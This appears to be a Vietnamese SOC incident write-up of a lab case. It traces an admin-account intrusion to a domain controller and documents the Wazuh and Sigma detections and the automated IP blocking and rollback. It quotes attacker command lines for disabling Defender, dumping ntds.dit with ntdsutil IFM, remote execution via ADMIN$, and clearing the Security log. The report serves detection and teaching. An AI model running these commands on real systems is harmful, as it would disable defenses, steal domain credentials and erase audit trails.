# CASE 02: LATERAL MOVEMENT, CREDENTIAL DUMPING & TSRO BOUNDED AUTHORITY

- **Ngày điều tra:** 2026-12-04
    
- **Người phân tích:** Kerios (SOC Analyst L2 / Detection Engineer)
    
- **Nguồn Telemetry:** Wazuh SIEM, Windows Sysmon, Windows Security, Nginx WAF, Cowrie Honeypot
    
- **Mức độ nghiêm trọng cuối cùng:** `P0Critical`
    

> **Ghi chú thay đổi hành vi (2026-12-18):** Lệnh chặn tự động `203.0.113.77` mô tả bên dưới xảy ra khi sự kiện Cowrie đi qua Wazuh và mọi sensor dùng chung một token. Từ bản vá ngày 2026-12-18, chỉ log do chính honeypot gửi lên (token `cowrie_shipper`) mới là nguồn zero-FP; sự kiện Cowrie do Wazuh chuyển tiếp chỉ ra `PREPARE_HITL` và chờ Analyst duyệt. Lý do: một token Wazuh bị lộ không được biến thành quyền chặn IP tùy ý. Phát lại Case 02 qua Wazuh hiện cho ra quyết định `PREPARE_HITL` cho `203.0.113.77`; luồng HITL Rollback vẫn kiểm chứng được ở purple lab.

> **Ghi chú phiên bản ATT&CK:** Báo cáo dùng ID cũ. Trong ATT&CK v20.1, MITRE thu hồi (revoke) các ID dưới đây và chuyển sang tactic mới *Defense Impairment* (`TA0112`):
> - `T1562.001` Disable or Modify Tools ➔ `T1685` Disable or Modify Tools
> - `T1070.001` Clear Windows Event Logs ➔ `T1685.005` Clear Windows Event Logs
>
> Sigma rule `sysmon_defender_ntds_and_logclear.yml` đã dùng ID mới. Wazuh rules `100605`, `100607`, `100608` giữ ID cũ vì Wazuh 4.9.2 ánh xạ `<mitre><id>` theo cơ sở dữ liệu ATT&CK đóng gói sẵn của nó.

## 1. Tóm Tắt Điều Hành (Executive Summary)

Trong ca trực đêm ngày 02/12/2026 (khung giờ 01:00 – 03:00 UTC), kẻ tấn công đã lợi dụng tài khoản quản trị bị chiếm đoạt là **`CORP\adm_tuan`** (đang nghỉ phép năm) từ máy trạm **`WS-DEV-07` (`10.0.10.29`)** để di chuyển ngang (Lateral Movement) qua giao thức SMB (`Logon Type 3`) sang máy chủ ứng dụng **`APP-ERP-01` (`10.0.10.20`)**. Tại đây, đối tượng thực thi mã từ xa qua dịch vụ Windows (`services.exe` ➔ `cmd.exe`), vô hiệu hóa Windows Defender và thêm thư mục `C:\ProgramData\PerfLogs` vào danh sách loại trừ trước khi tiếp tục nhảy sang Domain Controller **`DC-CORP-01`** để trích xuất cơ sở dữ liệu Active Directory (`ntds.dit` thông qua `ntdsutil.exe`) và xóa dấu vết nhật ký Security (`wevtutil.exe` / Event ID `1102`). Song song đó, hệ thống phản ứng tự động **Eldreda Sidecar (TSRO)** giữ IP quản trị nội bộ (`10.0.10.22`) ở trạng thái chờ duyệt (`PREPARE_HITL`) nhờ dải `protected_cidrs`, đồng thời ban đầu **`AUTO_EXECUTE` chặn hợp lý IP `203.0.113.77`** khi chạm bẫy Cowrie do IT chưa cập nhật policy; sau khi Analyst đối chiếu phiếu `CHG-2026-884` xác nhận đây là đội Pentest *CyberGuard* hợp pháp, cơ chế **HITL Auto-Rollback** đã tự động gỡ chặn cho đối tác ngay qua API.

## 2. Dòng Thời Gian Tấn Công (Attack Timeline — UTC)

| **Thời gian (UTC)** | **Host / Tài khoản** | **Hành vi Quan sát được trong Log** | **Kỹ thuật MITRE ATT&CK** | **Pha Cyber Kill Chain** |
| :--- | :--- | :--- | :--- | :--- |
| `01:14:00` – `01:15:30` | `EDGE-WAF-01` / `91.240.118.172` | Quét lỗ hổng Web tự động (`masscan-http/1.3`) thử truy cập `/wp-admin`, `eval-stdin.php`, SQLi (`OR 1=1`), `.git/config`. | `T1595.002` | Reconnaissance |
| `01:22:14` | `COWRIE-DMZ-01` / `203.0.113.77` | Đội Pentest thuê ngoài *CyberGuard* (phiếu `CHG-2026-884`, IT chưa whitelist) chạm SSH Honeypot (`sess-audit-884`) chạy `uname -a; id` ➔ bị chặn tự động rồi Analyst Rollback. | `T1059.004` | _(Authorized Pentest / Change Gap)_ |
| `01:35:40` | `COWRIE-DMZ-01` / `10.0.10.22` | Quản trị viên nội bộ (`sess-it-check`) đăng nhập nhầm vào Honeypot DMZ và chạy `whoami`. | `T1078` | _(Nhiễu / False Positive tiềm ẩn)_ |
|`01:48:11` – `01:48:12`|`APP-ERP-01` / `CORP\adm_tuan`|Đăng nhập mạng qua SMB (`Logon Type 3`, Event `4624`) kèm gán đặc quyền cao (`4672`) từ máy trạm `10.0.10.29` (`WS-DEV-07`).|`T1021.002`, `T1078.002`|Lateral Movement|
|`01:48:24`|`APP-ERP-01` / `NT AUTHORITY\SYSTEM`|`services.exe` sinh tiến trình con `cmd.exe` thực thi payload `\\10.0.10.29\ADMIN$\svchost_upd.exe -accepteula` qua thư mục chia sẻ ẩn.|`T1569.002`|Execution|
|`01:49:05`|`APP-ERP-01` / `NT AUTHORITY\SYSTEM`|Chạy PowerShell ẩn (`-NoP -W Hidden`) gọi `Add-MpPreference -ExclusionPath 'C:\ProgramData\PerfLogs'` và `Set-MpPreference -DisableRealtimeMonitoring $true`.|`T1562.001`|Defense Evasion|
|`01:51:18` – `01:51:19`|`DC-CORP-01` / `CORP\adm_tuan`|Tiếp tục di chuyển ngang từ `APP-ERP-01` (`10.0.10.20`) sang Domain Controller `DC-CORP-01` qua SMB (`Logon Type 3`, Event `4624` & `4672`).|`T1021.002`|Lateral Movement|
|`01:52:04` – `01:52:09`|`DC-CORP-01` / `NT AUTHORITY\SYSTEM`|`WmiPrvSE.exe` kích hoạt `ntdsutil.exe "ac i ntds" "ifm" "create full C:\ProgramData\PerfLogs\ad_snap" q q`, tạo bản sao `ntds.dit` (Sysmon Event `1` & `11`).|`T1003.003`|Credential Access|
|`01:53:22` – `01:53:23`|`DC-CORP-01` / `CORP\adm_tuan`|`WmiPrvSE.exe` gọi `wevtutil.exe cl Security` (Sysmon Event `1`) làm phát sinh sự kiện xóa nhật ký kiểm toán Security (Event ID `1102`).|`T1070.001`|Defense Evasion|

## 3. Bằng Chứng Log Trọng Yếu & Phân Tích Chuyên Sâu (Analyst Deep-Dive)

- **Truy vấn tìm kiếm đã dùng (PowerShell / JSON Log Hunting):**
    
    ```
    # Truy vết toàn bộ chuỗi hành vi của tài khoản nghi vấn adm_tuan và các công cụ quản trị bị lạm dụng
    Get-Content data/cases/case02/enterprise_telemetry.jsonl | ForEach-Object { $_ | ConvertFrom-Json } |
      Where-Object { $_.target_user -eq 'CORP\adm_tuan' -or $_.user -eq 'CORP\adm_tuan' -or $_.command_line -match 'ADMIN\$|MpPreference|ntdsutil|wevtutil' } |
      Format-Table timestamp, host, log_source, event_id, src_ip, command_line
    ```
    
- **Trích đoạn trường Log quyết định (Key Artifacts — Pyramid of Pain):**
    
    1. **Thực thi dịch vụ từ xa (`T1569.002` — `seq_id: c02-00661`):**
        
        - _Parent_ $\rightarrow$ _Child:_ `C:\Windows\System32\services.exe` $\rightarrow$ `C:\Windows\System32\cmd.exe`
            
        - _CommandLine:_ `cmd.exe /c \\10.0.10.29\ADMIN$\svchost_upd.exe -accepteula`
            
        - _Nhận định:_ Dịch vụ hệ thống chuẩn không bao giờ sinh `cmd.exe` để gọi tệp thực thi ngụy trang (`svchost_upd.exe`) từ thư mục chia sẻ ẩn `ADMIN$` của một máy trạm nội bộ (`10.0.10.29`).
            
    2. **Vô hiệu hóa phòng thủ có chủ đích (`T1562.001` — `seq_id: c02-00670`):**
        
        - _Parent_ $\rightarrow$ _Child:_ `cmd.exe` $\rightarrow$ `powershell.exe`
            
        - _CommandLine:_ `powershell.exe -NoP -W Hidden -Command "Add-MpPreference -ExclusionPath 'C:\ProgramData\PerfLogs'; Set-MpPreference -DisableRealtimeMonitoring $true"`
            
        - _Nhận định:_ Thay vì dùng mã hóa Base64 (`-enc`) dễ bị phát hiện, kẻ tấn công sử dụng trực tiếp cmdlet quản trị Defender để tắt giám sát thời gian thực và đưa `C:\ProgramData\PerfLogs` vào vùng miễn trừ quét trước khi trích xuất dữ liệu nhạy cảm.
            
    3. **Trích xuất cơ sở dữ liệu Active Directory (`T1003.003` — `seq_id: c02-00709` & `c02-00711`):**
        
        - _Parent_ $\rightarrow$ _Child:_ `C:\Windows\System32\wbem\WmiPrvSE.exe` $\rightarrow$ `C:\Windows\System32\ntdsutil.exe`
            
        - _CommandLine:_ `ntdsutil.exe "ac i ntds" "ifm" "create full C:\ProgramData\PerfLogs\ad_snap" q q`
            
        - _File Create (Sysmon ID 11):_ `C:\ProgramData\PerfLogs\ad_snap\Active Directory\ntds.dit`
            
        - _Nhận định:_ Lợi dụng tính năng sao lưu _Install From Media (IFM)_ để chụp snapshot chứa toàn bộ file `ntds.dit` và `SYSTEM` hive mà không bị Windows khóa file, lưu thẳng vào thư mục `PerfLogs` đã được miễn trừ quét trước đó.
            
    4. **Xóa dấu vết nhật ký (`T1070.001` — `seq_id: c02-00733` & `c02-00734`):**
        
        - _CommandLine:_ `wevtutil.exe cl Security` (kèm Security Event `1102` ngay sau đó 1 giây) dưới ngữ cảnh `CORP\adm_tuan` thông qua WMI (`WmiPrvSE.exe`).
            
- **Tại sao khẳng định đây là True Positive chứ không phải hành vi quản trị bình thường?**
    
    - Tài khoản `CORP\adm_tuan` thực hiện chuỗi thao tác lúc 01:48 – 01:53 UTC (ngoài giờ làm việc, trong thời gian nhân sự này đang nghỉ phép) từ máy trạm phát triển `WS-DEV-07` (`10.0.10.29`).
        
    - Các hoạt động bảo trì hợp pháp trong cùng khung giờ đều thuộc về `CORP\adm_minh` (chạy `Patch-ERP.ps1` có chữ ký số `-ExecutionPolicy Signed` trên `APP-ERP-01` và `sc.exe \\APP-ERP-01 query MSSQLSERVER` từ `JUMP-IT-01`) hoặc `CORP\svc_backup` (chạy `VeeamAgent.exe --job NightlyDBBackup` trên `DB-PAYMENT-01`).
        

## 4. Detection Engineering & Phản Ứng Qua Eldreda Sidecar

- **Luật phát hiện tự viết (Custom Wazuh Rules & Sigma YAML):**
    
    - **Wazuh Rules (`configs/wazuh/local_rules.xml`, ID `100604` – `100608`, `level="12"`):** Kế thừa từ rule gốc JSON `100500`, bắt theo hành vi ở đỉnh _Pyramid of Pain_ (không hardcode IP `10.0.10.29`, user `adm_tuan` hay thư mục `ad_snap`):
        
        - `100604` (`T1569.002`): Bắt `services.exe` sinh `cmd.exe` hoặc gọi lệnh qua share ẩn `\\...\ADMIN$` / `\\...\C$`.
            
        - `100605` (`T1562.001`): Bắt `Set-MpPreference` (`DisableRealtimeMonitoring`) hoặc `Add-MpPreference` (`ExclusionPath`).
            
        - `100606` (`T1003.003`): Bắt `ntdsutil.exe` với tham số `ifm`, `ac i ntds`, `create full`.
            
        - `100607` & `100608` (`T1070.001`): Tách làm 2 rule độc lập cho `windows_sysmon` (`wevtutil.exe cl`/`clear-log`) và `windows_security` (`event_id = 1102`) để tránh lỗi logic AND giữa hai nguồn log khác nhau.
            
        - _Chống False Positive:_ Đạt **0 False Positive** trên toàn bộ 1.584 dòng log (không bắn nhầm vào `sc.exe ... query` và `Patch-ERP.ps1` của `CORP\adm_minh` hay tác vụ sao lưu của `CORP\svc_backup`).
            
    - **Sigma Rule (`data/knowledge/sigma_rules/sysmon_defender_ntds_and_logclear.yml`):** Sử dụng modifier `Image|re` và `CommandLine|contains` / `CommandLine|re` (tránh dùng `|endswith`), kết hợp khối loại trừ `and not filter_adm_minh_erp`.
        
- **Kết quả xử lý qua Eldreda Sidecar:**
    
    - **PIR-as-Code khớp:** `PIR-006` khớp các kỹ thuật `T1569.002`, `T1562.001`, `T1003.003`, `T1070.001` trên tài sản trọng yếu `APP-ERP-01` và `DC-CORP-01`, tự động nâng mức độ ưu tiên lên **`P0Critical`** (tổng cộng 10 Sigma rules nạp thành công và 7 sự kiện cảnh báo được Sidecar tiếp nhận).
        
    - **TSRO Bounded Authority:**
        
        - **IP ngoại biên `203.0.113.77` (`sess-audit-884`):** Tại thời điểm thực thi, vì IT Ops chưa cập nhật IP này vào `configs/tier0_policies.yml` nên Eldreda Sidecar xử lý hoàn toàn đúng trách nhiệm khi thấy IP ngoài Internet chạm bẫy Zero-FP `COWRIE-DMZ-01` ➔ kích hoạt **`AUTO_EXECUTE`** ghi `deny 203.0.113.77;` vào `data/waf_blocklist.conf`.
            
        - **IP nội bộ `10.0.10.22` (`JUMP-IT-01`, `sess-it-check`):** Dù chạm cùng Honeypot Cowrie, vì nằm trong dải **`protected_cidrs` (`10.0.0.0/8`)** nên TSRO ép xuống trạng thái **`PREPARE_HITL`**, tuyệt đối **không ghi** vào `data/waf_blocklist.conf` để tránh tự chặn máy nhảy quản trị nội bộ.
            
    - **Kiểm chứng Rollback:** Sau khi Analyst đối chiếu phiếu **`CHG-2026-884`** xác nhận `203.0.113.77` là đội Pentest hợp pháp *CyberGuard*, đã gửi `POST /api/v1/hitl/override` (`FALSE_POSITIVE`, `rollback_ip: "203.0.113.77"`) để kích hoạt **Auto-Rollback** ➔ hệ thống tự động xóa rule khỏi `DashMap`, ghi lại `data/waf_blocklist.conf` về `0 active blocks`, và trả về `RollbackVerification` xác nhận `still_blocked_after_rollback: false`.
        

## 5. Bài Học Tự Đúc Kết (Active Recall)

1. **Bản chất kỹ thuật IFM (`ntdsutil.exe`):** `ntdsutil` với tham số `ac i ntds` ➔ `ifm` ➔ `create full` không phải là kỹ thuật duy trì quyền truy cập (Persistence), mà là kỹ thuật đánh cắp thông tin xác thực cấp cao nhất trên Active Directory (`T1003.003`), cho phép kẻ tấn công trích xuất trọn vẹn file `ntds.dit` và `SYSTEM` hive ngay cả khi dịch vụ Domain Controller đang chạy và khóa tệp gốc.
    
2. **Kiến trúc luồng log & tách rule trên Wazuh:** Mỗi sự kiện đi qua Wazuh chỉ được đánh giá trên một bản ghi log đơn lẻ; do đó tuyệt đối không gộp điều kiện của hai `log_source` khác nhau (`windows_sysmon` và `windows_security`) vào cùng một rule vì sẽ tạo ra phép **AND** không bao giờ khớp. Đồng thời, khi ingest log định dạng JSON tập trung, rule phải kế thừa từ cây decoder JSON (`<if_sid>100500</if_sid>`) thay vì nhóm `eventchannel` mặc định.
    
3. **Nhận diện và xử lý Silent False Negative khi viết Detection Rule:** Một rule biên dịch không báo lỗi cú pháp vẫn có thể âm thầm bỏ lọt tấn công nếu sai tên trường (`eventid` của Cowrie vs `event_id` của Windows), nhầm toán tử chuỗi thường với Regex (`|contains` chứa `(?i)` thay vì `|re`), hoặc lệch tên biến selection trong mệnh đề `condition:` của Sigma.
    
4. **Giá trị của Bounded Authority (TSRO), Rollback & Quản trị Thay đổi (SANS PICERL Pha 6):** Tự động hóa phản ứng (`AUTO_EXECUTE`) áp dụng cho chỉ báo ngoại biên độ tin cậy cao (`203.0.113.77`) khi chưa được whitelist, nhưng vẫn phải đi kèm **HITL Auto-Rollback** để sửa sai tức thì khi lộ ra *Change Management Gap* (và sau sự cố phải hot-reload `POST /api/v1/policies/reload` trước giờ Pentest); đồng thời các IP thuộc `protected_cidrs` (`10.0.10.22`) luôn được giữ ở `PREPARE_HITL` để bảo vệ tính liên tục vận hành.